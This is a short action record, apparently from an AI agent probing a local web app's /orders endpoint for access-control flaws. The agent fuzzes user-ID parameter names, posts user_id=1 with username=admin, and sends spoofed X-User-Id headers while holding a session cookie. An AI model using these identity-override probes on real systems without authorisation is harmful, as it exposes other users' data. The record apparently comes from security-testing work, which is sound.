# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"orders_param_fuzz","params":{"exclude-size":"6476","fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":500,"max-requests":12,"timeout":10,"url":"http://127.0.0.1:33047/orders?{{params(p)}}=1","variables":{"p":["user_id","uid","id","account_id","user","username","owner_id","customer_id","userId","userid","account","customer"]}},"reason":"枚举 /orders 的参数名,看能否切换用户范围","tool_name":"do_http_request"},{"identifier":"orders_post_form_userid","params":{"form":{"user_id":"1","username":"admin"},"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":500,"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/orders"},"reason":"POST 方式尝试覆盖身份","tool_name":"do_http_request"},{"identifier":"orders_header_userid","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8","X-User":"admin","X-User-Id":"1"},"max-body-size":500,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/orders"},"reason":"自定义身份 header 测试","tool_name":"do_http_request"}]}
```

